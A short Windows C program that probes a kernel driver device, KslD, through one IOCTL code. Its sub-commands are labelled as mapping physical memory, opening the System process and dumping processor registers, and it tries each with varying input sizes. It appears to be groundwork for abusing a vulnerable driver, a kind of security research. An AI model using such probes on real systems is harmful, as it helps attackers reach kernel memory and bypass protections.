#include <windows.h>
#include <stdio.h>
#pragma comment(lib, "advapi32.lib")
#define KSLD_IOCTL 0x222044
int main(void) {
    HANDLE dev = CreateFileW(L"\\\\.\\KslD", GENERIC_READ|GENERIC_WRITE,
        FILE_SHARE_READ|FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) { printf("Cannot open: %lu\n", GetLastError()); return 1; }
    
    /* Probe sub-cmd 0x01 (ZwMapViewOfSection) with different input sizes */
    printf("=== Sub-cmd 0x01 with different input sizes ===\n");
    int sizes[] = {8, 16, 24, 32, 40, 48, 56, 64};
    for (int s = 0; s < 8; s++) {
        unsigned char in[64] = {};
        unsigned char out[4096] = {};
        *(unsigned long*)in = 0x01;
        *(unsigned long long*)(in+8) = 0x1000;  /* phys addr */
        *(unsigned long long*)(in+16) = 0x1000;  /* size */
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(dev, KSLD_IOCTL, in, sizes[s], out, 4096, &ret, NULL);
        printf("  insize=%d: ok=%d ret=%lu err=%lu\n", sizes[s], ok, (unsigned long)ret, ok?0:(unsigned long)GetLastError());
    }

    /* Probe sub-cmd 0x08 (ZwOpenProcess) with different input sizes */
    printf("\n=== Sub-cmd 0x08 with different input/output sizes ===\n");
    for (int s = 0; s < 8; s++) {
        unsigned char in[64] = {};
        unsigned char out[128] = {};
        *(unsigned long*)in = 0x08;
        *(unsigned long*)(in+4) = 4;  /* PID = System */
        *(unsigned long long*)(in+8) = 4;  /* PID again in different position */
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(dev, KSLD_IOCTL, in, sizes[s], out, 128, &ret, NULL);
        printf("  insize=%d: ok=%d ret=%lu err=%lu", sizes[s], ok, (unsigned long)ret, ok?0:(unsigned long)GetLastError());
        if (ok && ret >= 8) printf(" data=0x%llX", *(unsigned long long*)out);
        printf("\n");
    }

    /* Try sub-cmd 0x02 with processor index = 0 explicitly in different positions */
    printf("\n=== Sub-cmd 0x02 with processor=0 ===\n");
    {
        unsigned char in[32] = {};
        unsigned char out[512] = {};
        *(unsigned long*)in = 0x02;
        *(unsigned long*)(in+4) = 0;  /* processor 0 */
        DWORD ret = 0;
        if (DeviceIoControl(dev, KSLD_IOCTL, in, 24, out, 512, &ret, NULL)) {
            printf("ret=%lu\n", (unsigned long)ret);
            /* Check if any values are non-zero after the register names */
            for (int i = 0; i < 20 && i*16+8 < (int)ret; i++) {
                char name[9] = {}; memcpy(name, out+i*16, 8);
                unsigned long long val = *(unsigned long long*)(out+i*16+8);
                if (name[0]) printf("  %s = 0x%016llX\n", name, val);
            }
        }
    }

    CloseHandle(dev);
    return 0;
}
